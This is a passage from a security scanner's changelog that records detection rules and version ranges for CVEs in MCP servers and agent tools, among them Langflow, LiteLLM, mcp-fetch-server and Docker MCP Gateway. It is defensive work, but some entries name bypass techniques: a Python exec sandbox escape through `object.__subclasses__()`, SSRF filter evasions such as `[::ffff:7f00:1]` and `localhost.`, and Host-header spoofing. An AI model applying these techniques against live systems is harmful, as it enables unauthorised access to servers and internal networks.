after a module the linter imports runs as Python with the server's environment (CWE-427, CVSS
3.1 7.8, AWS bulletin 2026-208-aws). AWS's record names the product, with no package
coordinate.

Read in the wheels: 0.0.8 has no `workflow_linting.py`; 0.0.9 adds it with the bundle as
`cwd`; 0.1.9 is the same; 0.1.10 runs each linter from an empty directory with `-P`. The order
said to raise the HealthOmics floor to 0.1.10, but the row there,
`AAK-MCP-HEALTHOMICS-CVE-2026-15415-001`, belongs to CVE-2026-15415, the bundle path traversal
fixed in 0.0.36, and moving its floor would report 0.0.36 to 0.1.9 under that record. So this
record gets its own rule and the 0.0.36 row stays; 0.0.9 to 0.0.35 fire both. `latest` was
0.1.10, so a version must be stated. npm has no package of this name.

### CVE-2026-92146 (not filed): new pin 2026-12-03

**CKAN MCP Server gets `AAK-MCP-CKAN-CVE-2026-92146-001`: npm `@aborruso/ckan-mcp-server` below
0.4.119, MEDIUM.** `isBlockedIp`, the one decision behind the URL check and the connection-time
DNS check, compared IPv6 addresses with string prefixes, so the NAT64, 6to4 and
IPv4-compatible forms of internal IPv4 addresses passed, as literals or as AAAA records
(CWE-918, CVSS 3.1 6.8). GHSA-x32r-mh7g-q2rf gives every release up to 0.4.118, fixed in
0.4.119; the record names the GitHub project alone.

Read in the npm tarballs: `isBlockedIp` arrives in 0.4.108; 0.4.84 to 0.4.106 test IPv6
literals with the same prefixes inside `validateServerUrl`; 0.3.1 has no address check; 0.4.119
parses the address and classifies it. Every release below 0.4.119 lets these forms through, so
the row has no lower bound. The CKAN rule of 2026-08-15 has its floor at 0.4.112 for
CVE-2026-73846 and its siblings, fixed in 0.4.111 and 0.4.112, and raising it would report
0.4.112 to 0.4.118 under them, so this record gets its own rule; below 0.4.112 both fire.
`latest` was 0.4.147, so a version must be stated. PyPI's `ckan-mcp-server` is ondics's 0.0.1,
another project.

### CVE-2026-128877, CVE-2026-127066 and CVE-2026-120628 (not filed): new pins 2026-12-03

**Langflow gets three rules, one per record: PyPI `langflow` from 1.0.0 below 1.13.1.** IBM's
bulletin 7297616 (20 Nov) gives Langflow OSS 1.0.0 through 1.13.0 for every record it lists and
1.13.1 as the fix; NVD published these three on 3 Dec. `AAK-MCP-LANGFLOW-CVE-2026-128877-001`
(HIGH, CVSS 3.1 8.5, CWE-918): the agentic MCP endpoint's internal client took its address from
the request's Host header (`request.base_url`), so a signed-in caller sent the server's
authenticated requests, with the secrets the operator configured, to a host of their choosing.
`AAK-LANGFLOW-CVE-2026-127066-001` (MEDIUM, 6.5, CWE-94): the agent-to-agent discovery endpoint
let a caller with no credential run another user's flows; not an MCP surface.
`AAK-MCP-LANGFLOW-CVE-2026-120628-001` (MEDIUM, 5.4, CWE-266): MCP tool request handling ran
with the wrong privileges, so a signed-in user read data and deleted an administrator's flows.

Read at the release tags: `api/v1/agentic_mcp.py` is absent at v1.11.0, ships in v1.12.0 with
`request.base_url`, still has it at v1.13.0, and dials the listener's own address at v1.13.1
(86e36e80, langflow PR 16044); `api/v1/a2a.py` is absent at v1.10.0 and present at v1.11.0, and
1.13.1 adds an A2A discovery test (PR 16045) whose fix was not traced; the third record was not
traced to a commit. The rows take IBM's range, as the order asked, so releases without these
endpoints are reported, and so are 1.12.9 and 1.12.10, cut on 4 and 5 Nov from the 1.12 branch
with the 1.13.1 fixes backported (52494f2e); the limitations say so. 1.13.1rc0 to rc2 read as
1.13.1 and are not reported, though rc0 was uploaded on 25 Oct, before 86e36e80 was committed
on 28 Oct.

The CRITICAL rule `AAK-MCP-LANGFLOW-CVE-2026-12940-001` keeps its 1.13.0 floor: these records
are other flaws with another fix, so 1.13.0, which passed it, now fires the three new rules, and
every release from 1.0.0 below 1.13.0 fires all four. `latest` was 1.13.5, so the new rows need
a stated version (the CRITICAL row still reports an unversioned one). The records map to
`langflow` through the package map, so after `aak update` `AAK-KNOWN-VULN-001` reports them up
to 1.13.0 and stands down on the line each pin reports, measured. `langflow-base`, `lfx` and
the `langflowai/langflow` image are not read, as before.

### CVE-2026-142225 (not filed): new pin and image pin 2026-12-03

**DBHub gets `AAK-MCP-DBHUB-CVE-2026-142225-001`: npm `@bytebase/dbhub` and the image
`bytebase/dbhub` from 0.12.0, every release, MEDIUM.** `search_objects` turns a caller's LIKE
pattern into a regular expression with each `%` as `.*`, and a short pattern of many `%`
backtracks polynomially on Node's one event loop, so one client stalls every session (CWE-1333,
CVSS 3.1 6.5; 7.1 in 4.0). VulnCheck's record gives every release through 2.1.0 and names no
fix.

Read in the npm tarballs: 0.11.10 has no `likePatternToRegex`; 0.12.0 adds it with
`search_objects`; 2.1.0, the newest, builds the same expression, and so does main on 2 Dec. No
release is fixed, so the npm row is presence-only from 0.12.0 and an unversioned reference is
reported. The image row reads tags from 0.12.0 (Docker Hub has no 0.12.0 image, only 0.11.6 and
then 0.13.0) with its floor at 2.1.1, the next patch, and reports `latest`, pushed on 2 Dec
from main. The packageURL maps the record to npm, so after `aak update` `AAK-KNOWN-VULN-001`
reports releases below 0.12.0 and stands down on the pin's line, measured. The two DBHub rules
of 2026-11-26 stand.

### CVE-2026-142221 and CVE-2026-142222 (not filed): new pins 2026-12-03

**MCP Documentation Server gets `AAK-MCP-DOCSERVER-CVE-2026-142221-001` and
`AAK-MCP-DOCSERVER-CVE-2026-142222-001`: npm `@andrea9293/mcp-documentation-server` from 1.13.0,
every release, MEDIUM each.** The server starts a Web UI beside itself unless
`START_WEB_UI=false`, whose `/api/documents` routes take form-encoded posts with no credential,
so any page the user opens adds documents the assistant is later served (CSRF, CWE-352, CVSS
3.1 4.3); and the page writes a document title raw into search results, so a title holding
markup runs as script in the user's browser (stored XSS, CWE-79, 6.1). VulnCheck's two records
give every release through 1.15.3.

Read in the npm tarballs: 1.12.0 has no web server; 1.13.0 adds `web-server.js` with the open
routes and `express.urlencoded`, and `public/index.html` with `getDocTitle` unescaped; 1.15.3,
the newest, listens on 127.0.0.1 by default and is otherwise the same, and main has no later
fix. Two flaws, so two rules, one row each, presence-only from 1.13.0, so an unversioned
reference is reported. The packageURL maps both records to npm, so after `aak update`
`AAK-KNOWN-VULN-001` reports releases below 1.13.0 and stands down on the pins' line, measured.
CVE-2026-54504 (1.13.0 listened on every interface) was ruled on 2026-09-24 as having no
resolvable registry name; this is its package, and that row is not reopened here.

### CVE-2026-141546 (not filed): new pin 2026-12-03

**KiCad MCP Pro gets `AAK-MCP-KICAD-CVE-2026-141546-001`: `kicad-mcp-pro` below 4.20.1, on PyPI
and its npm launcher, MEDIUM.** The three variant export tools joined the `variant` and
`output_name` values to the output directory after the workspace check, so a caller wrote or
overwrote files outside `KICAD_MCP_WORKSPACE_ROOT` (CWE-22, CVSS 3.1 5.0); they need a
schematic-capable profile, not the default one. GHSA-wfmg-598x-58c5 gives every pip release up
to 4.20.0, fixed in 4.20.1.

Read in the wheels: 3.13.0, PyPI's first, already joins the names; 4.20.0 is the same; 4.20.1
(kicad-mcp-pro PR 1806) accepts a single name under the output directory. So the row has no
lower bound. npm's `kicad-mcp-pro` is the project's launcher (packages/mcp-npm): its bin runs
`uvx kicad-mcp-pro@VERSION` with its own version, so one row reads both registries, with no
ecosystem set. `latest` was 4.26.1 on both, so a version must be stated. The record names the
GitHub project alone, so `aak update` adds nothing for it.

### CVE-2026-142024 (not filed): new pin 2026-12-03

**n8n gets `AAK-N8N-CVE-2026-142024-001`: npm `n8n` 2.50.0 to 2.50.5, the record's six releases,
MEDIUM.** n8n's Agents can pause a run for a person to approve a tool call through Slack,
Teams, Telegram or WhatsApp; `handleAction` in `agent-chat-hitl-resume-handler.ts` resumes the
run a pressed button names for whoever pressed it, checking that the action resolves and the
run can resume but not who may decide it (CWE-862, CVSS 3.1 6.3). VulDB's record names n8n by
CPE, lists 2.50.0 to 2.50.5, says the exploit is public and that n8n did not answer, and names
no fix; VulDB's pages refuse automated reads, so the exploit was not read.

Read at the tags: the handler file is byte-identical from n8n@2.47.0 through n8n@2.50.6, which
became `latest` on 2 Dec, and main changes it without adding an approver check. The row takes
the record's range, as the order gave it, with its floor at 2.50.6 and a fix label that says no
release is named, as the DBHub 0-day row of 2026-11-26 does; 2.47.0 to 2.49.x and 2.50.6 carry
the same handler and are not reported, and the limitation says so. The Agents module is not an
MCP surface, so the rule carries no OWASP MCP id. The record maps to no package, so `aak update`
adds nothing for it; the older n8n rows stand.

### CVE-2026-128115 (not filed): read again 2026-12-03

**claw-code: still no rule, no pin row and no second ledger row.** The order asked for a row
again. Checked on 2026-12-03: ultraworkers/claw-code's newest release is still v0.1.16 (27 Nov,
main's head 0492eb3a), and its Rust workspace still sets `publish = false`. crates.io's
`claw-code` is still avala-ai's 0.1.0, a stub for the renamed `agent-code`. PyPI's `claw-code`
0.2.0 to 0.2.3 (9 Apr) was published from instructkr/claw-code, the repository's earlier name,
but it is a Python REPL for Ollama whose 0.2.3 wheel has no MCP config reader, and its 0.2.x
numbers never meet the record's 0.1.11 to 0.1.16, so a pin there would judge another program's
versions. npm has no `claw-code`, Docker Hub's `ultraworkers` namespace is empty, and GHCR
answers for `ultraworkers/claw-code` as it does for a missing image. The 2026-12-02 row stands; a
second would re-date the record on the latency page.

### CVE-2026-76092, CVE-2026-76093, CVE-2026-76094, CVE-2026-76095, CVE-2026-76097, CVE-2026-76099, CVE-2026-55887 and CVE-2025-64443 (not filed): new rule 2026-12-03

**Docker MCP Gateway's eight records go to `AAK-MCP-GATEWAY-DEPLOY-001`, a rule written beside
this batch for the `docker/mcp-gateway` image and `docker mcp gateway run`.** The gateway is a
Go program, shipped as the `docker mcp` CLI plugin and the Docker Hub image, on neither npm nor
PyPI; the GHSAs name the Go module `github.com/docker/mcp-gateway`, and no record carries a
package coordinate, so `aak update` adds nothing for any of them. Read in the records and the
vendor's advisories:

- CVE-2026-76092 (GHSA-g879-4j4f-6vj7, CVSS 4.0 9.2, CWE-306): in container mode the
  bearer-token middleware is never installed; 0.25.0 below 0.43.1.
- CVE-2026-76093 (GHSA-625j-rw87-4ghr, 2.3, CWE-918): a server definition's remote URL is
  dialed with no host allowlist; 0.13.0 below 0.43.1.
- CVE-2026-76094 (GHSA-6m8f-w97w-99h7, 7.7, CWE-347): image signature checks are off by default
  and cover only `mcp/` images; 0.4.1 below 0.43.1.
- CVE-2026-76095 (GHSA-6pq5-p7fc-7xhq, 6.8, CWE-22): a `file://` server reference reads any
  host path; 0.35.0 below 0.43.1.
- CVE-2026-76097 (GHSA-m5m2-mrxf-7j7q, 5.7, CWE-862): aggregated servers share one tool
  namespace, the last writer winning; 0.25.0 below 0.43.1.
- CVE-2026-76099 (GHSA-mqq5-qh4g-2g8g, 9.0, CWE-862): `mcp-add` and `mcp-config-set` have no
  authorization gate, and catalog volume templates expand caller config into bind mounts, the
  Docker socket included; 0.9.3 below 0.43.1.
- CVE-2026-55887 (GHSA-r2xf-7jw5-pjg6, 8.7, CWE-88, published by NVD on 15 Sep): an image's
  `io.docker.server.metadata` label sets volumes, user and extra hosts on the `docker run`
  line; 0.21.0 below 0.42.2.
- CVE-2025-64443 (GHSA-46gc-mwh4-cc5r, CVSS 4.0 7.3 and NVD's 3.1 9.6, CWE-749, published on 3
  Dec 2025): DNS rebinding in the sse and streaming transports; every release up to 0.27.0,
  fixed in 0.28.0.

Six are fixed in 0.43.1 (released on 25 Jun; the GHSAs were published on 9 Jul),
CVE-2026-55887 in 0.42.2 and CVE-2025-64443 in 0.28.0. Docker Hub's `docker/mcp-gateway` holds
v0.24.0, v0.40.0 to v0.40.4, v0.42.0 to v0.42.3, v0.43.0 to v0.43.3 and v0.44.1 to v0.44.3, each
with a `dind-` build, plus `v1` (25 Jul 2025) and `v2` and `latest` (both 23 Jul 2026, after
v0.43.3, with no version label); v0.43.0 and v0.43.2 have images but no GitHub release. How the
rule reads those tags is the rule's own; this section records the dispositions.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-142487 | 9.8 | joinly (image `ghcr.io/joinly-ai/joinly`) | **New image pin** `AAK-MCP-JOINLY-CVE-2026-142487-001` (CRITICAL): v0.3.2 up to v0.5.3, read at the tags; fixed in v0.5.4. The server is on no package registry (PyPI's `joinly` is another project), so the pin reads the image tag. | not filed |
| CVE-2026-142216 | 7.5 | `gemini-mcp-tool` (npm) | **New pin** `AAK-MCP-GEMINIMCPTOOL-CVE-2026-142216-001` (HIGH): every release from 1.0.3, read in the tarballs (the record gives through 1.1.8); no fixed release, so an unversioned reference is reported. | not filed |
| CVE-2026-142134 | 7.8 | `awslabs.aws-healthomics-mcp-server` (PyPI) | **New pin** `AAK-MCP-HEALTHOMICS-CVE-2026-142134-001` (HIGH): 0.0.9 up to 0.1.9, read in the wheels; fixed in 0.1.10. The 0.0.36 row of CVE-2026-15415 stays. A stated version required. | not filed |
| CVE-2026-92146 | 6.8 | `@aborruso/ckan-mcp-server` (npm) | **New pin** `AAK-MCP-CKAN-CVE-2026-92146-001` (MEDIUM): every release below 0.4.119, read in the tarballs; the 0.4.112 row stays. A stated version required. | not filed |
| CVE-2026-128877 | 8.5 | `langflow` (PyPI) | **New pin** `AAK-MCP-LANGFLOW-CVE-2026-128877-001` (HIGH): 1.0.0 up to 1.13.0, IBM's range (the endpoint ships in 1.12.0, read at the tags); fixed in 1.13.1. A stated version required. | not filed |
| CVE-2026-127066 | 6.5 | `langflow` (PyPI) | **New pin** `AAK-LANGFLOW-CVE-2026-127066-001` (MEDIUM): 1.0.0 up to 1.13.0, IBM's range (the A2A routes ship in 1.11.0, read at the tags); fixed in 1.13.1. A stated version required. Not an MCP surface. | not filed |
| CVE-2026-120628 | 5.4 | `langflow` (PyPI) | **New pin** `AAK-MCP-LANGFLOW-CVE-2026-120628-001` (MEDIUM): 1.0.0 up to 1.13.0, IBM's range; fixed in 1.13.1. A stated version required. | not filed |
| CVE-2026-142225 | 6.5 | `@bytebase/dbhub` (npm, image `bytebase/dbhub`) | **New pin** `AAK-MCP-DBHUB-CVE-2026-142225-001` (MEDIUM): every release from 0.12.0, read in the tarballs (the record gives through 2.1.0), and the image's tags from 0.12.0 and `latest`; no fixed release, so an unversioned reference is reported. | not filed |
| CVE-2026-142221 | 4.3 | `@andrea9293/mcp-documentation-server` (npm) | **New pin** `AAK-MCP-DOCSERVER-CVE-2026-142221-001` (MEDIUM): every release from 1.13.0, where the Web UI arrives, read in the tarballs (the record gives through 1.15.3); no fixed release, so an unversioned reference is reported. | not filed |
| CVE-2026-142222 | 6.1 | `@andrea9293/mcp-documentation-server` (npm) | **New pin** `AAK-MCP-DOCSERVER-CVE-2026-142222-001` (MEDIUM): every release from 1.13.0, read in the tarballs (the record gives through 1.15.3); no fixed release, so an unversioned reference is reported. | not filed |
| CVE-2026-141546 | 5.0 | `kicad-mcp-pro` (PyPI and its npm launcher) | **New pin** `AAK-MCP-KICAD-CVE-2026-141546-001` (MEDIUM): every release below 4.20.1, read in the wheels, on both registries, since the npm package launches the PyPI release of its own number. A stated version required. | not filed |
| CVE-2026-142024 | 6.3 | `n8n` (npm) | **New pin** `AAK-N8N-CVE-2026-142024-001` (MEDIUM): 2.50.0 to 2.50.5, the record's six releases, with no fix named; 2.50.6 has the same handler and is not reported. A stated version required. Not an MCP surface. | not filed |
| CVE-2026-76092 | 9.2 (4.0) | Docker MCP Gateway (image `docker/mcp-gateway`, `docker mcp gateway run`) | **New rule** `AAK-MCP-GATEWAY-DEPLOY-001`, written beside this batch: 0.25.0 below 0.43.1, GHSA-g879-4j4f-6vj7. | not filed |
| CVE-2026-76093 | 2.3 (4.0) | Docker MCP Gateway (image `docker/mcp-gateway`, `docker mcp gateway run`) | **New rule** `AAK-MCP-GATEWAY-DEPLOY-001`, written beside this batch: 0.13.0 below 0.43.1, GHSA-625j-rw87-4ghr. | not filed |
| CVE-2026-76094 | 7.7 (4.0) | Docker MCP Gateway (image `docker/mcp-gateway`, `docker mcp gateway run`) | **New rule** `AAK-MCP-GATEWAY-DEPLOY-001`, written beside this batch: 0.4.1 below 0.43.1, GHSA-6m8f-w97w-99h7. | not filed |
| CVE-2026-76095 | 6.8 (4.0) | Docker MCP Gateway (image `docker/mcp-gateway`, `docker mcp gateway run`) | **New rule** `AAK-MCP-GATEWAY-DEPLOY-001`, written beside this batch: 0.35.0 below 0.43.1, GHSA-6pq5-p7fc-7xhq. | not filed |
| CVE-2026-76097 | 5.7 (4.0) | Docker MCP Gateway (image `docker/mcp-gateway`, `docker mcp gateway run`) | **New rule** `AAK-MCP-GATEWAY-DEPLOY-001`, written beside this batch: 0.25.0 below 0.43.1, GHSA-m5m2-mrxf-7j7q. | not filed |
| CVE-2026-76099 | 9.0 (4.0) | Docker MCP Gateway (image `docker/mcp-gateway`, `docker mcp gateway run`) | **New rule** `AAK-MCP-GATEWAY-DEPLOY-001`, written beside this batch: 0.9.3 below 0.43.1, GHSA-mqq5-qh4g-2g8g. | not filed |
| CVE-2026-55887 | 8.7 (4.0) | Docker MCP Gateway (image `docker/mcp-gateway`, `docker mcp gateway run`) | **New rule** `AAK-MCP-GATEWAY-DEPLOY-001`, written beside this batch: 0.21.0 below 0.42.2, GHSA-r2xf-7jw5-pjg6. Published by NVD on 2026-09-15, never ledgered before. | not filed |
| CVE-2025-64443 | 9.6 | Docker MCP Gateway (image `docker/mcp-gateway`, `docker mcp gateway run`) | **New rule** `AAK-MCP-GATEWAY-DEPLOY-001`, written beside this batch: every release below 0.28.0, GHSA-46gc-mwh4-cc5r (CVSS 4.0 7.3). Published by NVD on 2025-12-03, never ledgered before. | not filed |

## 2026-12-02 (v0.6.37): agent and MCP records of 30 Nov to 2 Dec and LiteLLM's KEV entry, 16 new rules

Twenty-four records, read against NVD's API record and the CVE record as saved on 2026-12-02
(tests/fixtures/nvd_cna), and against the wheels, the npm tarballs, the release tags and the
image tags: eighteen published from 30 Nov to 2 Dec, LiteLLM's CVE-2026-40217, which CISA added
to its KEV list on 18 Nov, the three codebase-memory-mcp records of 20 Nov asked about again, and
two older records found beside them and never ledgered, CVE-2026-53869 (Hermes Agent) and
CVE-2025-65513 (mcp-fetch-server). The watcher filed none. Fourteen new PyPI and npm pins and two
new image pins carry nineteen of them; CVE-2026-102735 joins the mcp-server-kubernetes rule of
2026-11-26 with no bound moved; claw-code publishes nothing a project can declare or launch; the
codebase-memory-mcp rows stand. Where a range below differs from the record's, the section says
why. LiteLLM's pin follows the GHSA and PYSEC range, below 1.83.10, though 1.83.9 already ships the
fixed sandbox. Each claim is measured on a firing fixture and a negative one, in
tests/test_cve_batch_2026_12_02.py.

### CVE-2026-137189 (not filed): new pin and image pin 2026-12-02

**Jupyter MCP Server gets `AAK-MCP-JUPYTER-CVE-2026-137189-001`: PyPI `jupyter-mcp-server` and the
image `datalayer/jupyter-mcp-server` below 2.1.3, CRITICAL.** The middleware 1.0.3 added to keep
`/api/connect`, `/api/stop` and `/api/healthz` local compared `request.url.hostname`, which
Starlette builds from the Host header the client sends, so a request from any address with `Host:
localhost` passed. With `--insecure-mcp-noauth` the caller replaces the Jupyter backend; with
`--mcp-token` it reaches the health route only. GHSA-f8rf-rcrx-h6r9 and the record give below 2.1.3
with no lower bound; the CVSS 4.0 score is 9.3 and there is no 3.1 score.

Read in the wheels: 0.4.0 has no management route, 0.5.0 to 1.0.2 check nothing on them (the
CVE-2026-77318 rule), 1.0.3 and 2.1.2 check the Host header alone, and 2.1.3 (5db55d55, not in
v2.1.2) also asks that the TCP peer be loopback. The row takes the record's range as it stands, so
0.1.0 to 0.4.0, which have no such route, are reported too, and 0.5.0 to 1.0.2 get both Jupyter
rules. Each image is built from its release tag's source; Docker Hub has 0.0.1 to 0.0.6 (early 2025,
not read), 0.4.0 to 2.1.2, and 2.1.3 and later, and `latest` was the 2.2.6 digest, so the image row
reports every tag below 2.1.3 and never `latest`. `latest` on PyPI was 2.2.6 as well, so a version
must be stated. After `aak update` OSV's GHSA reaches `AAK-KNOWN-VULN-001`, which stands down where
the pin reports the same line.

### CVE-2026-40217 (not filed): new pin 2026-12-02

**LiteLLM gets `AAK-MCP-LITELLM-CVE-2026-40217-001`: PyPI `litellm` from 1.81.8 below 1.83.10, HIGH,
on CISA's KEV list since 2026-11-18.** `POST /guardrails/test_custom_code` ran a caller's guardrail
code with `exec` under a hand-rolled sandbox (forbidden patterns, then a code validator, and empty
`__builtins__`) that bytecode-level techniques escape. MITRE's record names no version, only "through
2026-04-08" and a hash. GHSA-wxxx-gvqv-xp7p and PYSEC-2026-2601 give 1.81.8 up to below 1.83.10,
while the GHSA's prose says 1.83.11 and Snyk says below 1.83.9.

Read in the wheels: 1.81.7 has no custom-code guardrail; 1.81.8 adds the endpoint behind any key;
1.82.6 asks for a proxy-admin key; 1.83.8 still runs `exec` after `validate_custom_code`; 1.83.9,
published two days after 0a1b4427 ("replace custom_code sandbox with RestrictedPython"), ships
`custom_code/sandbox.py` and pins `restrictedpython==8.1` for the proxy extra, and the guardrail
files and the endpoint in 1.83.10 and 1.83.11 are the same, file for file. The row follows the
GHSA and PYSEC range, so 1.83.9 is reported, as `AAK-KNOWN-VULN-001` reports it from the same GHSA
after `aak update`; the feed stands down on the line the pin reports, measured. The rule states the
1.83.9 finding as a fact. `latest` was 1.112.0, so a version must be stated. Every release in the range is below 1.84.0, where `AAK-MCP-LITELLM-CVE-2026-59822-001`
(which reports a bare `litellm` too) also fires; that row and CVE-2026-114612's stay as they were.
The KEV listing is an incident reference, `CISA-KEV-2026-11-18-LITELLM`, as PHP's and Brotli's are,
and not a `cve_references` entry, which OpenVEX, the advisory body and the coverage map read as CVE
ids.

### CVE-2026-140348 (not filed): new pin 2026-12-02

**PraisonAIUI gets `AAK-MCP-AIUI-CVE-2026-140348-001`: PyPI `aiui` from 0.3.56 below 0.3.155,
CRITICAL.** With `AUTH_ENFORCE=true`, the setting the deployment guide gives for a public instance,
`AuthEnforcementMiddleware` asked for a key only under `/api/`, while the same handlers answer at
`/agents`, `/sessions`, `/run` and `/teams`, so anyone could read the configuration, create sessions
and run the agents. VulnCheck's record names PraisonAI with `pkg:pypi/aiui` below 0.3.155, and
GHSA-2v5m-57pq-r9j3, filed in MervinPraison/PraisonAI because `praisonai claw` serves this app, gives
up to 0.3.154.

Read in the wheels: 0.3.1 has no server; 0.3.2 brings the server with `/sessions` and `/run`;
`AUTH_ENFORCE` and the middleware's `/api/` test arrive in 0.3.56 and are still there in 0.3.154;
0.3.155 asks for a key on every path but health, login, the page shell and static code. The row
starts at 0.3.56, where the flaw the record describes arrives, and the packageURL takes the record
to `AAK-KNOWN-VULN-001` after `aak update`, which reports the earlier releases and stands down on
0.3.56 to 0.3.154, measured. `latest` was 0.3.199 (praisonai 4.8.6 requires 0.3.194 or later), so a
version must be stated. The app manages MCP servers but serves none, so the rule carries no OWASP
MCP id; its name takes the pin table's `AAK-MCP-` prefix, as the litellm and praisonai rows do.
npm's `aiui` is a 2017 package of another project and npm's `praisonaiui` the TypeScript client.

### CVE-2026-141591 and CVE-2025-65513 (not filed): new pin 2026-12-02

**mcp-fetch-server gets `AAK-MCP-FETCHSERVER-CVE-2026-141591-001`: npm `mcp-fetch-server` below
1.2.0, HIGH.** The server's tools fetch a URL the caller names. From 1.1.0 `validateUrl` and
`validateResolvedIp` asked the `private-ip` package about the bare hostname and refused
`localhost` by name only, so the hex form of an IPv4-mapped IPv6 literal (`[::ffff:7f00:1]`), a
trailing dot (`localhost.`) and `*.localhost` names reached loopback, internal hosts and cloud
metadata. VulnCheck's record and GHSA-rmj9-628v-jcc7 give 1.1.0 below 1.2.0. The CVSS 3.1 score is
8.6, HIGH; the 9.2 CRITICAL is CVSS 4.0's.

Read in the npm tarballs: 1.0.2's `Fetcher.js` hands the whole URL, not its host, to
`is_ip_private`, which is CVE-2025-65513 (NVD's CPE range ends at 1.0.2, CVSS 3.1 7.5; the
vendor's GHSA-gjvx-gmhv-q5p2 gives 1.1.0 as the fix). 1.1.0 and 1.1.2 test the bare hostname as
above. 1.2.0 strips trailing dots, refuses `localhost` and every `*.localhost` name, and tests each
address against its own reserved ranges, mapped IPv6 included. The vendor published two more
advisories fixed in 1.2.0 the same day, with no CVE id: GHSA-fpff-ph4c-32c8 (DNS rebinding between
the check and the fetch, redirects, single-record DNS checks and a caller-chosen proxy, every
release up to 1.1.2) and GHSA-rq4f-4qjc-8cww (`fetch_youtube_transcript`'s yt-dlp call, from 1.1.0).
So every release below 1.2.0 is affected by one of them, the row has no lower bound, and the 2025
record, never ledgered here, joins the rule at the same band. `latest` was 2.0.1, so a version must
be stated; the README's `npx mcp-fetch-server` is not reported. PyPI's `mcp-fetch-server` (0.1.x,
a placeholder author) is another project. The packageURL maps the 2026 record to npm, so
`AAK-KNOWN-VULN-001` also reports it after `aak update` and stands down where this rule reports the
same line. `AAK-SSRF-MAPPED-001` reads Python guards only and does not fire on either tarball.

### CVE-2026-140133 (not filed): new pin 2026-12-02

**mcp-use gets `AAK-MCP-MCPUSE-CVE-2026-140133-001`: PyPI `mcp-use` from 1.4.1, every release,
HIGH.** A client built with `code_mode=True` registers an `execute_code` MCP tool, and
`CodeExecutor` runs its code with `exec` in the client's own process after cutting `__builtins__`
to an allowlist, which attribute access walks past (`().__class__` to `object.__subclasses__()`
to `subprocess.Popen`). VulDB's record names mcp-use by CPE and lists 1.7.0 and 1.7.1. The issue it
cites, mcp-use issue 2816, quotes GHSA-j72j-pww4-gg46 (not published; the API returns 404) and was
closed on 2026-10-09 by the maintainer, who answered that the built-in Python and TypeScript
executors are not meant for production and that agent code belongs in an external sandbox
provider.

Read in the wheels: 1.3.13 and 1.4.0 have no code mode; 1.4.1 adds `client/code_executor.py` and
`connectors/code_mode.py`; 1.7.1, the newest on PyPI, builds the same namespace. No release is
fixed, so the row is presence-only from 1.4.1 and an unversioned reference is reported, as the
OpenHands row does; it reads the version, not whether code mode is on. npm's `mcp-use` is the
TypeScript line on its own 1.x and 2.x numbers, which the record does not name, so the row is
PyPI's. The record maps to no package, so `aak update` adds nothing for it.

### CVE-2026-140425 and CVE-2026-53869 (not filed): new pin 2026-12-02

**Hermes Agent gets `AAK-HERMES-CVE-2026-140425-001`: PyPI `hermes-agent` below 0.22.7, every
release on PyPI, HIGH.** The dashboard (`hermes dashboard`, 127.0.0.1:9119) puts its session
token in index.html and allowed CORS from `http://localhost` and `http://127.0.0.1` on any port,
so a page served on another local port reads the token from `GET /` and drives the API, and
from 0.16.0, where the chat WebSockets are on by default, `/api/ws`. VulnCheck's record gives
0.16.0 below 0.22.7. Read in the wheels: 0.13.0, PyPI's first release, already has the any-port
rule, the token in index.html, `/api/env/reveal` and `PUT /api/config`; up to 0.15.2 the chat
WebSockets stay off unless the dashboard starts with `--tui`. At the tags, v0.22.6 keeps the rule
and v0.22.7 (NousResearch PR 146636) trusts only the bound origin, for CORS and the WebSockets. So
the row has no lower bound, and the 0.16.0 start is where the record's command path is on by
default.

CVE-2026-53869, published in June and never ledgered, joins it. Before 0.15.0 the WebSocket
upgrades (`/api/pty`, `/api/ws`, `/api/pub`, `/api/events`) checked the peer address and not the
Host or Origin header, so a DNS rebinding page reached them. Its record says below 0.16.0; read in
the wheels, 0.13.0 and 0.14.0 lack the check and 0.15.0 has it on all four routes (PR 31685, merged
as d9ec9058 on 2026-05-24, which the release tag of 0.15.0 contains). Its range sits inside this
rule's at the same band, so one rule carries both, and `AAK-KNOWN-VULN-001`, which reports both
records' packageURL entries after `aak update`, stands down on the same line for either.

PyPI's newest `hermes-agent` was 0.19.0 on 2026-12-02 and the fix ships only from GitHub, so an
unversioned reference is reported. npm's `hermes-agent` is an unofficial bridge
(wyrtensi/hermes-agent-npm) whose release of each number checks out the upstream tag of that
number; the record does not name it, and the row is PyPI's. Docker Hub's
`nousresearch/hermes-agent` is tagged by date (`v2026.6.5`) up to 0.21.5 and by release from
0.21.6, `latest` being 0.23.5; its docker guide at v0.22.6 runs the dashboard only with
`HERMES_DASHBOARD=1`, bound to 0.0.0.0 behind an auth provider, whose gated mode puts no token in
index.html, so no image row was added. Not an MCP surface.

### CVE-2026-140426 (not filed): new pin 2026-12-02

**`@zereight/mcp-gitlab` gets `AAK-MCP-GITLAB-ZEREIGHT-CVE-2026-140426-001`: npm from 2.1.26
below 3.0.0, MEDIUM.** The server can hold a client to some projects with
`GITLAB_ALLOWED_PROJECT_IDS` or a session project scope, and its `list_ci_catalog_resources` and
`get_ci_catalog_resource` tools sent GraphQL with the server's token and never asked that list,
so a held client read the instance's CI/CD catalog and other projects' READMEs and component
specs. VulnCheck's record names `pkg:npm/%40zereight/mcp-gitlab` from 2.1.26 below 3.0.0, and the
code agrees at both ends: 2.1.25 has the allowlist and no catalog tools, 2.1.26 adds both to the
default `ci` toolset unchecked, 2.3.31, the last 2.x release, is unchanged, and 3.0.0 (1165ed71)
checks the resource's project first and refuses the listing under `ENABLE_STRICT_PROJECT_SCOPE`.

npm's next line folds: 2.3.32-next.268 to next.271 already carry 1165ed71 and read as 2.3.32,
so they are reported; the rule says so. `latest` was 3.1.1, so a version must be stated. The
packageURL maps the record to npm, so `AAK-KNOWN-VULN-001` also reports it after `aak update`,
and stands down where this rule reports the same line. A release below 2.1.30 also gets the
CRITICAL `AAK-MCP-GITLAB-ZEREIGHT-CVE-2026-61560-001`, whose floor does not move.

### CVE-2026-137187 (not filed): new pin 2026-12-02

**The same package gets `AAK-MCP-GITLAB-ZEREIGHT-CVE-2026-137187-001`: from 2.2.5 below 2.3.7,
MEDIUM.** `gitlab_api_request`, the raw REST tool of the opt-in `api` toolset, ran
`assertProjectAllowlist`, which returned without a check for any path it could read no project
id from, so group, user, search and instance paths, and redirects to them, went out with the
server's token past the allowlist. GHSA-5xhm-p3jx-2fmc gives 2.2.5 to 2.3.6, patched in 2.3.7.
